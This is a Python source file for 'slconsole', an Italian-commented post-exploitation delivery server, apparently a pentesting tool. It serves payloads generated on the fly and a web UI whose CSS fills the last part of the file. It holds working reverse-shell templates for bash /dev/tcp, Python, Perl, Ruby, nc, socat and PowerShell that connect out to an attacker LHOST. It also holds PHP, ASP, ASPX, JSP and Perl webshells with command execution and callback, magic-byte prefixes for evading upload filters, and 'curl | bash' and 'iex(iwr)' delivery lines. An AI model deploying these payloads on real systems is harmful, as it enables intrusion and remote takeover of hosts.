"""Quick-Delivery HTTP Server per slconsole.

Server HTTP in background che serve utility di post-exploitation:
  - Endpoint dinamici (/upgrade, /rev, /sh) che generano payload al volo
  - File statici dalla cartella static/ (linpeas.sh, winpeas.exe, ecc.)
  - Piattaforma web SLWeb per consultare notes, vuln e tools
"""
from __future__ import annotations

import html
import base64
import http.server
import itertools
import json
import os
import random
import re
import socket
import socketserver
import shutil
import subprocess
import threading
from pathlib import Path
from urllib.parse import quote, unquote

PROJECT_ROOT = Path(__file__).resolve().parent
STATIC_ROOT = PROJECT_ROOT / "static"
VULN_ROOT = PROJECT_ROOT / "vuln"
NOTES_ROOT = PROJECT_ROOT / "notes"
TOOL_ROOT = PROJECT_ROOT / "tool"
LOOT_ROOT = PROJECT_ROOT / "loot"
TIPS_FILE = PROJECT_ROOT / "assets" / "tips.txt"
SEALSAY_FILE = PROJECT_ROOT / "assets" / "sealion_say.txt"
PENTEST_QUESTIONS_FILE = PROJECT_ROOT / "data" / "pentest_questions.json"

_VERSION_FILE = PROJECT_ROOT / "VERSION"
_SL_VERSION = _VERSION_FILE.read_text(encoding="utf-8").strip() if _VERSION_FILE.exists() else "0.0.0"

def _sl_version_hash() -> str:
    import subprocess as _sp
    try:
        sha = _sp.check_output(
            ["git", "rev-parse", "--short=8", "HEAD"],
            cwd=PROJECT_ROOT, stderr=_sp.DEVNULL,
        ).decode().strip()
    except Exception:
        sha = "unknown"
    return f"{_SL_VERSION}-{sha}"

_server: socketserver.TCPServer | None = None
_thread: threading.Thread | None = None
_lhost: str = ""
_lport: int = 2727
_srv_port: int = 2727

_log_entries: list[dict] = []
_entry_numbers = itertools.count(1)  # condiviso da log server e catch
_log_lock = threading.Lock()
_LOG_MAX = 500

# ---------------------------------------------------------------------------
# Catch — OOB listener state
# ---------------------------------------------------------------------------
_catch_servers: dict[str, dict] = {}
_catch_lock = threading.Lock()
_CATCH_LOG_MAX = 500
_catch_tokens: list[str] = []


def parsed_query_flags(raw_path: str) -> str:
    q = raw_path.split("?", 1)[1] if "?" in raw_path else ""
    return q.split("&")[0].split("=")[0] if q else ""


def set_lport(port: int) -> str:
    global _lport
    if not (1 <= port <= 65535):
        return f"Porta non valida: {port} (1-65535)"
    _lport = port
    return f"LPORT aggiornato a {_lport}"


def set_port(port: int) -> str:
    global _srv_port
    if not (1 <= port <= 65535):
        return f"Porta non valida: {port} (1-65535)"
    _srv_port = port
    if _server is not None:
        stop()
        return start(port=_srv_port, lhost=_lhost)
    return f"Porta server aggiornata a {_srv_port} (effettiva al prossimo avvio)"


def get_default_ip() -> str:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def discover_interfaces() -> list[tuple[str, str]]:
    """Return list of (interface_name, ipv4_address) for non-loopback interfaces."""
    results: list[tuple[str, str]] = []
    try:
        out = subprocess.run(
            ["ip", "-4", "-o", "addr", "show"],
            capture_output=True, text=True, timeout=5,
        )
        for line in out.stdout.strip().splitlines():
            parts = line.split()
            if len(parts) >= 4:
                iface = parts[1]
                addr = parts[3].split("/")[0]
                if addr != "127.0.0.1":
                    results.append((iface, addr))
    except Exception:
        fallback = get_default_ip()
        if fallback != "127.0.0.1":
            results.append(("default", fallback))
    return results


UPGRADE_TEMPLATE = r"""#!/bin/bash
# === slconsole shell upgrade ===
# Apre una nuova reverse shell con TTY verso {lhost}:{lport}

# Metodo 1: python3 — full PTY (preferito)
if command -v python3 >/dev/null 2>&1; then
    echo "[+] python3 trovato — reverse shell PTY..."
    python3 -c '
import pty,socket,os,sys
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("{lhost}",{lport}))
os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2)
os.environ["TERM"]="xterm-256color"
pty.spawn("/bin/bash")
' &
    exit 0
fi

# Metodo 2: python2
if command -v python >/dev/null 2>&1; then
    echo "[+] python trovato — reverse shell PTY..."
    python -c '
import pty,socket,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("{lhost}",{lport}))
os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2)
os.environ["TERM"]="xterm-256color"
pty.spawn("/bin/bash")
' &
    exit 0
fi

# Metodo 3: perl
if command -v perl >/dev/null 2>&1; then
    echo "[+] perl trovato — reverse shell..."
    perl -e '
use Socket;
socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));
connect(S,sockaddr_in({lport},inet_aton("{lhost}")));
open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");
exec("/bin/bash -i");
' &
    exit 0
fi

# Metodo 4: ruby
if command -v ruby >/dev/null 2>&1; then
    echo "[+] ruby trovato — reverse shell..."
    ruby -rsocket -e '
s=TCPSocket.new("{lhost}",{lport})
[0,1,2].each{{|fd| IO.new(s.fileno).tap{{|io| io.reopen(IO.new(fd))}} rescue nil}}
$stdin.reopen(s);$stdout.reopen(s);$stderr.reopen(s)
exec("/bin/bash -i")
' &
    exit 0
fi

# Metodo 5: bash /dev/tcp (no PTY ma quasi sempre disponibile)
if [ -e /dev/tcp ] || bash -c 'echo' 2>/dev/null; then
    echo "[+] bash /dev/tcp — reverse shell..."
    bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1' &
    exit 0
fi

# Metodo 6: ncat (da nmap)
if command -v ncat >/dev/null 2>&1; then
    echo "[+] ncat trovato — reverse shell..."
    ncat {lhost} {lport} -e /bin/bash &
    exit 0
fi

# Metodo 7: nc con -e (non tutte le versioni lo supportano)
if command -v nc >/dev/null 2>&1; then
    nc -h 2>&1 | grep -q '\-e' && {{
        echo "[+] nc -e trovato — reverse shell..."
        nc {lhost} {lport} -e /bin/bash &
        exit 0
    }}
fi

# Metodo 8: socat (se disponibile localmente)
if command -v socat >/dev/null 2>&1; then
    echo "[+] socat trovato — reverse shell TTY..."
    socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{lhost}:{lport} &
    exit 0
fi

echo "[-] Nessun metodo disponibile per l'upgrade."
echo "    Usa /upgrade2 per upgrade in-place (senza nuova connessione)."
exit 1
"""

UPGRADE2_TEMPLATE = r"""#!/bin/bash
# === slconsole in-place shell upgrade ===
# Upgrada la shell corrente a TTY interattiva senza aprire nuove connessioni.
# Frecce, tab, Ctrl+C, history — tutto funziona.

echo "[*] Upgrade in-place della shell corrente..."

# Metodo 1: python3 — full PTY con raw mode + resize
if command -v python3 >/dev/null 2>&1; then
    echo "[+] python3 trovato — spawning full TTY..."
    python3 -c '
import pty,os,sys,select,termios,tty,struct,fcntl,signal
old=termios.tcgetattr(sys.stdin)
try:
    pid,fd=pty.fork()
    if pid==0:
        os.environ["TERM"]=os.environ.get("TERM","xterm-256color")
        os.execvp("/bin/bash",["/bin/bash","-i"])
    def resize(s=None,f=None):
        try:
            w=struct.pack("HHHH",0,0,0,0)
            r=fcntl.ioctl(sys.stdout,termios.TIOCGWINSZ,w)
            fcntl.ioctl(fd,termios.TIOCSWINSZ,r)
        except:pass
    signal.signal(signal.SIGWINCH,resize)
    resize()
    tty.setraw(sys.stdin)
    while True:
        r,_,_=select.select([sys.stdin,fd],[],[])
        if sys.stdin in r:
            d=os.read(sys.stdin.fileno(),1024)
            if not d:break
            os.write(fd,d)
        if fd in r:
            d=os.read(fd,1024)
            if not d:break
            os.write(sys.stdout.fileno(),d)
except:pass
finally:termios.tcsetattr(sys.stdin,termios.TCSADRAIN,old)
'
    exit 0
fi

# Metodo 2: python2 — stesso approccio
if command -v python >/dev/null 2>&1; then
    echo "[+] python trovato — spawning full TTY..."
    python -c '
import pty,os,sys,select,termios,tty,struct,fcntl,signal
old=termios.tcgetattr(sys.stdin)
try:
    pid,fd=pty.fork()
    if pid==0:
        os.environ["TERM"]=os.environ.get("TERM","xterm-256color")
        os.execvp("/bin/bash",["/bin/bash","-i"])
    def resize(s=None,f=None):
        try:
            w=struct.pack("HHHH",0,0,0,0)
            r=fcntl.ioctl(sys.stdout,termios.TIOCGWINSZ,w)
            fcntl.ioctl(fd,termios.TIOCSWINSZ,r)
        except:pass
    signal.signal(signal.SIGWINCH,resize)
    resize()
    tty.setraw(sys.stdin)
    while True:
        r,_,_=select.select([sys.stdin,fd],[],[])
        if sys.stdin in r:
            d=os.read(sys.stdin.fileno(),1024)
            if not d:break
            os.write(fd,d)
        if fd in r:
            d=os.read(fd,1024)
            if not d:break
            os.write(sys.stdout.fileno(),d)
except:pass
finally:termios.tcsetattr(sys.stdin,termios.TCSADRAIN,old)
'
    exit 0
fi

# Metodo 3: script (frecce funzionano, meno controllo)
if command -v script >/dev/null 2>&1; then
    echo "[+] script trovato — spawning TTY..."
    SHELL=/bin/bash script -qc /bin/bash /dev/null
    exit 0
fi

# Metodo 4: expect
if command -v expect >/dev/null 2>&1; then
    echo "[+] expect trovato — spawning TTY..."
    expect -c 'spawn /bin/bash; interact'
    exit 0
fi

# Metodo 5: perl
if command -v perl >/dev/null 2>&1; then
    echo "[+] perl trovato — spawning shell..."
    perl -e 'exec "/bin/sh";'
    exit 0
fi

# Metodo 6: ruby
if command -v ruby >/dev/null 2>&1; then
    echo "[+] ruby trovato — spawning shell..."
    ruby -e 'exec "/bin/sh"'
    exit 0
fi

# Metodo 7: lua
if command -v lua >/dev/null 2>&1; then
    echo "[+] lua trovato — spawning shell..."
    lua -e 'os.execute("/bin/sh")'
    exit 0
fi

# Metodo 8: awk
if command -v awk >/dev/null 2>&1; then
    echo "[+] awk trovato — spawning shell..."
    awk 'BEGIN {system("/bin/sh")}'
    exit 0
fi

# Metodo 9: /bin/sh -i (ultimo tentativo)
if [ -x /bin/sh ]; then
    echo "[+] fallback a /bin/sh -i..."
    /bin/sh -i
    exit 0
fi

echo "[-] Nessun metodo disponibile per l'upgrade in-place."
echo "    Usa /upgrade per upgrade via nuova connessione socat."
exit 1
"""

REVSHELL_BASH = "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1\n"

REVSHELL_PYTHON = (
    "python3 -c 'import socket,subprocess,os;"
    "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
    's.connect(("{lhost}",{lport}));'
    "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
    "subprocess.call([\"/bin/bash\",\"-i\"])'\n"
)

# Reverse shell PowerShell (Windows): compatibile cmd.exe e powershell.exe.
# Servita da /revps — delivery: powershell -c "iex(iwr http://LHOST:PORT/revps -UseBasicParsing)"
REVSHELL_PS = (
    "$c=New-Object Net.Sockets.TCPClient('{lhost}',{lport});"
    "$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};"
    "while(($i=$s.Read($b,0,$b.Length)) -ne 0){{"
    "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
    "$o=(iex $d 2>&1|Out-String);"
    "$o2=$o+'PS '+(pwd).Path+'> ';"
    "$sb=([text.encoding]::ASCII).GetBytes($o2);"
    "$s.Write($sb,0,$sb.Length);$s.Flush()}};"
    "$c.Close()\n"
)

# Reverse shell Python per Windows: usa cmd.exe e pipe con thread
# (os.dup2 non funziona sui socket Windows). Funziona da cmd.exe e PowerShell.
REVSHELL_PYWIN = (
    "python -c \"import socket,subprocess,threading;"
    "s=socket.socket();s.connect(('{lhost}',{lport}));"
    "p=subprocess.Popen('cmd.exe',stdin=subprocess.PIPE,stdout=subprocess.PIPE,"
    "stderr=subprocess.STDOUT);"
    "threading.Thread(target=lambda:[s.sendall(x) for x in "
    "iter(lambda:p.stdout.read(1),b'')],daemon=True).start();"
    "[(p.stdin.write(d),p.stdin.flush()) for d in iter(lambda:s.recv(4096),b'')]\"\n"
)

# ---------------------------------------------------------------------------
# WebShell to RCE — webshell con reverse shell integrata
# ---------------------------------------------------------------------------
# Ogni template usa {lhost} e {lport}: al download vengono compilati.
# Visitando la pagina senza parametri parte la reverse shell verso il
# listener socat; con ?cmd= si ottiene esecuzione comandi singola.

WEBSHELL_PHP = """<?php
// SeaLion WebShell-to-RCE (php)
$LHOST = "{lhost}"; $LPORT = {lport};
if (isset($_REQUEST['cmd'])) {{ system($_REQUEST['cmd']); exit; }}
$sock = @fsockopen($LHOST, $LPORT);
if ($sock) {{
    $proc = proc_open('/bin/sh -i', array(0=>$sock, 1=>$sock, 2=>$sock), $pipes);
}}
?>
"""

WEBSHELL_ASP = '''<%
' SeaLion WebShell-to-RCE (classic asp)
If Request("cmd") <> "" Then
    Set sh = CreateObject("WScript.Shell")
    Set ex = sh.Exec("cmd.exe /c " & Request("cmd"))
    Response.Write(ex.StdOut.ReadAll())
Else
    Set sh = CreateObject("WScript.Shell")
    sh.Run "powershell -nop -c ""$c=New-Object Net.Sockets.TCPClient('{lhost}',{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($o2);$s.Write($sb,0,$sb.Length);$s.Flush()}}""", 0, True
End If
%>
'''

WEBSHELL_ASPX = """<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Net.Sockets" %>
<%
// SeaLion WebShell-to-RCE (aspx)
if (Request["cmd"] != null) {{
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + Request["cmd"];
    p.StartInfo.RedirectStandardOutput = true;
    p.StartInfo.UseShellExecute = false;
    p.Start();
    Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
}} else {{
    try {{
        TcpClient c = new TcpClient("{lhost}", {lport});
        Stream s = c.GetStream();
        Process p = new Process();
        p.StartInfo.FileName = "cmd.exe";
        p.StartInfo.RedirectStandardInput = true;
        p.StartInfo.RedirectStandardOutput = true;
        p.StartInfo.UseShellExecute = false;
        p.Start();
        StreamWriter sw = new StreamWriter(s);
        sw.AutoFlush = true;
        new System.Threading.Thread(() => {{
            int r; byte[] buf = new byte[4096];
            while ((r = s.Read(buf, 0, buf.Length)) > 0)
                p.StandardInput.BaseStream.Write(buf, 0, r);
        }}).Start();
        new System.Threading.Thread(() => {{
            int r; char[] buf = new char[4096];
            while ((r = p.StandardOutput.Read(buf, 0, buf.Length)) > 0)
                sw.Write(buf, 0, r);
        }}).Start();
        p.WaitForExit();
    }} catch {{}}
}}
%>
"""

WEBSHELL_JSP = """<%@ page import="java.io.*" %>
<%
// SeaLion WebShell-to-RCE (jsp)
String cmd = request.getParameter("cmd");
if (cmd != null) {{
    Process p = Runtime.getRuntime().exec(cmd);
    BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String l; while ((l = r.readLine()) != null) {{ out.println(l); }}
}} else {{
    String host = "{lhost}"; int port = {lport};
    String shell = System.getProperty("os.name").toLowerCase().contains("win") ? "cmd.exe" : "/bin/bash";
    Process p = new ProcessBuilder(shell).redirectErrorStream(true).start();
    java.net.Socket s = new java.net.Socket(host, port);
    InputStream pi = p.getInputStream(), si = s.getInputStream();
    OutputStream po = p.getOutputStream(), so = s.getOutputStream();
    while (!s.isClosed()) {{
        while (pi.available() > 0) so.write(pi.read());
        while (si.available() > 0) po.write(si.read());
        so.flush(); po.flush();
        Thread.sleep(50);
        try {{ p.exitValue(); break; }} catch (Exception e) {{}}
    }}
    p.destroy(); s.close();
}}
%>
"""

WEBSHELL_PERL = """#!/usr/bin/perl
# SeaLion WebShell-to-RCE (perl cgi)
use CGI; use Socket;
my $q = CGI->new; print $q->header("text/plain");
if (my $c = $q->param("cmd")) {{ print `$c`; exit; }}
socket(S, PF_INET, SOCK_STREAM, getprotobyname("tcp"));
connect(S, sockaddr_in({lport}, inet_aton("{lhost}")));
open(STDIN, ">&S"); open(STDOUT, ">&S"); open(STDERR, ">&S");
exec("/bin/sh -i");
"""

WEBSHELL_TEMPLATES: dict[str, dict[str, str]] = {
    "php":  {"label": "PHP (.php)",   "ext": "php",  "template": WEBSHELL_PHP},
    "asp":  {"label": "ASP (.asp)",   "ext": "asp",  "template": WEBSHELL_ASP},
    "aspx": {"label": "ASPX (.aspx)", "ext": "aspx", "template": WEBSHELL_ASPX},
    "jsp":  {"label": "JSP (.jsp)",   "ext": "jsp",  "template": WEBSHELL_JSP},
    "perl": {"label": "Perl (.cgi)",  "ext": "cgi",  "template": WEBSHELL_PERL},
}

# Magic bytes per upload filter bypass (content sniffing / double extension)
WEBSHELL_FORMATS: dict[str, dict[str, object]] = {
    "none": {"label": "Nessuno (estensione reale)", "magic": b"", "suffix": ""},
    "gif":  {"label": ".gif",  "magic": b"GIF89a;\n",                          "suffix": ".gif"},
    "img":  {"label": ".img",  "magic": b"GIF89a;\n",                          "suffix": ".img"},
    "jpg":  {"label": ".jpg",  "magic": b"\xff\xd8\xff\xe0" + b"\x00" * 12,    "suffix": ".jpg"},
    "png":  {"label": ".png",  "magic": b"\x89PNG\r\n\x1a\n" + b"\x00" * 8,    "suffix": ".png"},
    "pdf":  {"label": ".pdf",  "magic": b"%PDF-1.4\n",                         "suffix": ".pdf"},
}

INDEX_TEMPLATE = """<!DOCTYPE html>
<html><head><title>slconsole delivery</title></head><body>
<h2>slconsole — Quick Delivery Server</h2>
<h3>Endpoint dinamici</h3>
<ul>
  <li><code>curl {base}/upgrade | bash</code> — Upgrade shell (socat/python pty)</li>
  <li><code>curl {base}/upgrade2 | bash</code> — Upgrade in-place (no nuova connessione)</li>
  <li><code>curl {base}/rev</code> — Reverse shell Bash</li>
  <li><code>curl {base}/sh</code> — Reverse shell Python</li>
  <li><code>curl {base}/revps</code> — Reverse shell PowerShell (Windows): <code>powershell -c "iex(iwr {base}/revps -UseBasicParsing)"</code></li>
  <li><code>curl {base}/winseal</code> — WinSeal enum Windows: <code>powershell -ep bypass -c "iex(iwr {base}/winseal?ol -UseBasicParsing)"</code></li>
</ul>
<h3>File statici</h3>
<ul>
{file_list}
</ul>
<p><em>LHOST: {lhost} | LPORT: {lport}</em></p>
</body></html>
"""


# ---------------------------------------------------------------------------
# Web UI — Piattaforma per consultare notes, vuln, tools
# ---------------------------------------------------------------------------

_CSS = """\
*{margin:0;padding:0;box-sizing:border-box}
@import url('https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;600;700&display=swap');
:root{--bg:#0d1117;--surface:#151b23;--surface2:#1c2333;--border:#2a3142;
--text:#c9d1d9;--text2:#6e7681;--accent:#3fb950;--accent2:#56d364;
--green:#3fb950;--green2:#56d364;--red:#f85149;--yellow:#d29922;
--code-bg:#0d1117;--hover:#1c2333;--glow:0 0 20px rgba(63,185,80,.08)}
body{font-family:'JetBrains Mono','Fira Code','Cascadia Code',monospace;
background:var(--bg);color:var(--text);line-height:1.6;min-height:100vh;font-size:14px}
a{color:var(--accent);text-decoration:none}a:hover{color:var(--accent2)}
::selection{background:var(--accent);color:var(--bg)}

/* Topbar */
.topbar{background:var(--surface);border-bottom:1px solid var(--border);
padding:10px 24px;display:flex;align-items:center;justify-content:space-between;
position:sticky;top:0;z-index:10}
.topbar-left{display:flex;align-items:center;gap:20px}
.topbar .logo{font-size:16px;font-weight:700;color:var(--text);display:flex;
align-items:center;gap:8px}
.topbar .logo .prompt{color:var(--green);font-weight:700}
.topbar nav{display:flex;gap:2px;align-items:center}
.topbar nav>a{font-size:13px;color:var(--text2);padding:5px 12px;border-radius:4px;
transition:all .15s;font-weight:500}
.topbar nav>a:hover{background:var(--hover);color:var(--text)}
.topbar nav>a.active{color:var(--accent);background:rgba(63,185,80,.1)}
.nav-drop{position:relative}
.nav-drop>.nav-drop-btn{font-size:13px;color:var(--text2);padding:5px 12px;border-radius:4px;
transition:all .15s;font-weight:500;cursor:pointer;user-select:none}
.nav-drop:hover>.nav-drop-btn,.nav-drop>.nav-drop-btn.active{background:var(--hover);color:var(--text)}
.nav-drop>.nav-drop-btn.active{color:var(--accent);background:rgba(63,185,80,.1)}
.nav-drop-menu{display:none;position:absolute;top:100%;left:0;background:var(--surface);
border:1px solid var(--border);border-radius:6px;padding:4px 0;min-width:150px;
box-shadow:0 4px 12px rgba(0,0,0,.3);z-index:20;margin-top:2px}
.nav-drop:hover .nav-drop-menu{display:block}
.nav-drop-menu a{display:block;padding:7px 16px;font-size:13px;color:var(--text2);
font-weight:500;transition:all .15s}
.nav-drop-menu a:hover{background:var(--hover);color:var(--text)}
.nav-drop-menu a.active{color:var(--accent)}

/* Home layout */
.home-layout{display:grid;grid-template-columns:220px 1fr;gap:0;
min-height:calc(100vh - 45px)}

.sidebar{display:flex;flex-direction:column;gap:0;
background:var(--surface);border-right:1px solid var(--border);padding:16px}
.info-box{padding:12px 0;font-size:13px;border-bottom:1px solid var(--border)}
.info-box:last-child{border-bottom:none}
.info-box .label{color:var(--text2);font-size:11px;text-transform:uppercase;
letter-spacing:.5px;margin-bottom:4px;font-weight:600}
.info-box .value{color:var(--text);font-weight:500}
.info-box a{color:var(--accent);font-weight:500;font-size:12px;word-break:break-all}
.cat-list{list-style:none;margin-top:4px}
.cat-list li{padding:3px 0;display:flex;justify-content:space-between}
.cat-list li a{color:var(--text);font-weight:500}
.cat-list li a:hover{color:var(--accent)}
.cat-list .cnt{color:var(--text2);font-size:12px}

.main-area{padding:24px 32px;display:flex;flex-direction:column;min-height:0}

/* Sealsay — bubble on the right of the art */
.seal-container{flex:1;display:flex;flex-direction:column;align-items:center;
justify-content:center}
.seal-scene{display:flex;align-items:flex-start;gap:0;position:relative}
.seal-art{color:var(--text2);font-size:11px;line-height:1.2;white-space:pre;
flex-shrink:0;cursor:pointer;user-select:none;-webkit-user-select:none}
.seal-bubble-wrap{display:flex;flex-direction:column;justify-content:flex-start;
padding-top:0}
.seal-bubble{border:1px solid var(--border);border-radius:4px;padding:12px 16px;
font-size:13px;color:var(--text);max-width:480px;position:relative;
background:var(--surface2);margin-left:4px}
.seal-bubble::before{content:'';position:absolute;left:-7px;top:14px;
width:12px;height:12px;background:var(--surface2);border-left:1px solid var(--border);
border-bottom:1px solid var(--border);transform:rotate(45deg)}

/* Terminal input */
.terminal-input{margin-top:auto;padding-top:16px;font-size:13px;
border-top:1px solid var(--border);position:relative}
.terminal-input .prompt-line{display:flex;align-items:center;gap:0}
.terminal-input .user{color:var(--green)}
.terminal-input .path{color:var(--accent)}
.terminal-input input{background:none;border:none;color:var(--text);
font-family:inherit;font-size:13px;outline:none;flex:1;caret-color:var(--accent);
padding:0;margin-left:4px;min-width:0}
.terminal-input input::placeholder{color:var(--text2)}
/* Terminal output */
#term-output{font-size:13px;line-height:1.7;max-height:340px;overflow-y:auto;
padding-bottom:6px;white-space:pre-wrap;word-break:break-word}
#term-output .t-prompt{color:var(--green)}
#term-output .t-cmd{color:var(--text)}
#term-output .t-line{color:var(--text2)}
#term-output .t-accent{color:var(--accent)}
#term-output .t-grn{color:var(--green)}
#term-output .t-head{color:var(--accent);font-weight:600}
#term-output .t-section{color:var(--green);font-weight:700;text-transform:uppercase;font-size:11px;letter-spacing:1px}
#term-output .t-entry{margin:1px 0}
.suggestions{position:absolute;bottom:100%;left:0;right:0;
background:var(--surface);border:1px solid var(--border);border-radius:4px;
margin-bottom:4px;display:none;overflow:hidden}
.suggestions.open{display:block}
.suggestions .sug{padding:8px 14px;font-size:13px;cursor:pointer;
display:flex;justify-content:space-between;color:var(--text);transition:background .1s}
.suggestions .sug:hover,.suggestions .sug.active{background:var(--hover)}
.suggestions .sug .sug-name{color:var(--accent);font-weight:600}
.suggestions .sug .sug-cnt{color:var(--text2);font-size:12px}

/* Inner pages */
.container{max-width:900px;margin:0 auto;padding:32px 24px 80px}

.page-title{font-size:22px;font-weight:700;margin-bottom:6px;
display:flex;align-items:center;gap:10px}
.page-title::before{content:'>';color:var(--green);font-weight:700}
.page-sub{color:var(--text2);font-size:12px;margin-bottom:24px}

.item-list{list-style:none}
.item-list li{border-bottom:1px solid var(--border)}
.item-list li a{display:flex;align-items:baseline;gap:8px;padding:12px 14px;
color:var(--text);font-size:14px;transition:background .1s;border-radius:4px}
.item-list li a:hover{background:var(--hover)}
.item-list li a .item-name{font-weight:600;color:var(--accent)}
.item-list li a .item-desc{color:var(--text2);font-size:12px}

.breadcrumb{font-size:12px;color:var(--text2);margin-bottom:18px;
display:flex;align-items:center;gap:6px;flex-wrap:wrap}
.breadcrumb a{color:var(--text2)}
.breadcrumb a:hover{color:var(--accent)}
.breadcrumb span{color:var(--text2)}

/* Markdown */
.md-content{font-size:14px;line-height:1.75}
.md-content h1{font-size:26px;font-weight:700;margin:28px 0 10px;
border-bottom:1px solid var(--border);padding-bottom:8px;color:var(--text)}
.md-content h2{font-size:20px;font-weight:600;margin:24px 0 8px;
border-bottom:1px solid var(--border);padding-bottom:6px;color:var(--text)}
.md-content h3{font-size:16px;font-weight:600;margin:20px 0 6px;color:var(--accent)}
.md-content p{margin:8px 0}
.md-content ul,.md-content ol{margin:8px 0 8px 20px}
.md-content li{margin:3px 0}
.md-content code{background:var(--surface2);padding:2px 6px;border-radius:3px;
font-size:12.5px;font-family:inherit;border:1px solid var(--border);color:var(--accent2)}
.md-content pre{background:var(--code-bg);border:1px solid var(--border);
border-radius:6px;padding:14px;overflow-x:auto;margin:14px 0}
.md-content pre code{background:none;border:none;padding:0;font-size:12.5px;
color:var(--text)}
.md-content blockquote{border-left:2px solid var(--accent);padding:6px 14px;
margin:10px 0;background:var(--surface);border-radius:0 4px 4px 0;color:var(--text2)}
.md-content table{border-collapse:collapse;width:100%;margin:14px 0;font-size:13px}
.md-content th,.md-content td{border:1px solid var(--border);padding:8px 12px;
text-align:left}
.md-content th{background:var(--surface);font-weight:600;color:var(--accent);
font-size:12px;text-transform:uppercase;letter-spacing:.3px}
.md-content tr:nth-child(even) td{background:rgba(255,255,255,.01)}
.md-content tr:hover td{background:var(--hover)}
.md-content hr{border:none;border-top:1px solid var(--border);margin:20px 0}
.md-content strong{color:#fff;font-weight:600}
.md-content a{color:var(--accent)}

/* Table scroll wrapper (injected by JS) */
.table-scroll{overflow-x:auto;-webkit-overflow-scrolling:touch;margin:14px 0}
.table-scroll table{margin:0}

/* Static / files */
.file-card{background:var(--surface);border:1px solid var(--border);
border-radius:6px;padding:12px 16px;margin:6px 0;display:flex;
align-items:center;justify-content:space-between;transition:border-color .15s}
.file-card:hover{border-color:var(--accent)}
.file-card .fname{font-weight:600;font-size:13px;color:var(--accent)}
.file-card .fsize{color:var(--text2);font-size:12px}
.file-card .fcmd{font-size:11px;color:var(--text2);word-break:break-all}
.file-card .fcmd-os{display:inline-block;min-width:34px;margin-right:4px;padding:0 4px;
border:1px solid var(--border);border-radius:3px;font-size:9px;text-transform:uppercase;
color:var(--accent);text-align:center}
.file-card .actions{display:flex;gap:6px;margin-left:12px;flex-shrink:0}

.btn{display:inline-flex;align-items:center;gap:5px;padding:5px 12px;border-radius:4px;
font-size:12px;cursor:pointer;border:1px solid var(--border);background:var(--surface);
color:var(--text);transition:all .15s;text-decoration:none;font-family:inherit}
.btn:hover{background:var(--hover);border-color:var(--accent)}
.btn-primary{background:var(--accent);color:var(--bg);border-color:var(--accent);
font-weight:600}
.btn-primary:hover{background:var(--accent2)}
.btn-danger{color:var(--red);border-color:rgba(248,81,73,.4)}
.btn-danger:hover{background:rgba(248,81,73,.1)}
.btn-group{display:flex;gap:8px;margin-bottom:16px;flex-wrap:wrap}

.modal-overlay{display:none;position:fixed;inset:0;background:rgba(0,0,0,.7);z-index:100;
align-items:center;justify-content:center}
.modal-overlay.open{display:flex}
.modal{background:var(--surface);border:1px solid var(--border);border-radius:8px;
padding:24px;width:90%;max-width:520px}
.modal h3{margin-bottom:14px;font-size:16px;color:var(--text);display:flex;
align-items:center;gap:8px}
.modal h3::before{content:'>';color:var(--green)}
.modal input[type=text],.modal textarea{width:100%;padding:10px 12px;border-radius:4px;
border:1px solid var(--border);background:var(--bg);color:var(--text);font-size:13px;
font-family:inherit;margin-bottom:10px}
.modal textarea{min-height:180px;resize:vertical}
.modal .modal-actions{display:flex;gap:8px;justify-content:flex-end;margin-top:6px}

.editor-wrap{margin-top:16px}
.editor-wrap textarea{width:100%;min-height:400px;padding:14px;border-radius:6px;
border:1px solid var(--border);background:var(--code-bg);color:var(--text);
font-family:inherit;font-size:13px;line-height:1.6;resize:vertical}
.editor-topbar{display:flex;align-items:center;justify-content:space-between;
margin-bottom:10px}
.editor-topbar .fname{font-size:16px;font-weight:700;color:var(--accent)}
.save-status{font-size:12px;color:var(--text2);margin-left:12px}

/* Search bar */
.topbar-right{display:flex;align-items:center;gap:10px}
.version-tag{font-size:11px;color:var(--text2);opacity:.6;white-space:nowrap}
.search-box{position:relative}
.search-box input{background:var(--bg);border:1px solid var(--border);border-radius:4px;
padding:5px 12px;color:var(--text);font-family:inherit;font-size:12px;width:220px;
outline:none;transition:border-color .15s}
.search-box input:focus{border-color:var(--accent)}
.search-box input::placeholder{color:var(--text2)}
.search-results{position:absolute;top:100%;right:0;width:380px;max-height:420px;
overflow-y:auto;background:var(--surface);border:1px solid var(--border);
border-radius:6px;margin-top:6px;display:none;z-index:20;
box-shadow:0 8px 24px rgba(0,0,0,.4)}
.search-results.open{display:block}
.sr-item{display:flex;flex-direction:column;gap:2px;padding:10px 14px;
color:var(--text);text-decoration:none;border-bottom:1px solid var(--border);
transition:background .1s}
.sr-item:last-child{border-bottom:none}
.sr-item:hover{background:var(--hover)}
.sr-tag{font-size:10px;text-transform:uppercase;letter-spacing:.5px;
color:var(--green);font-weight:600}
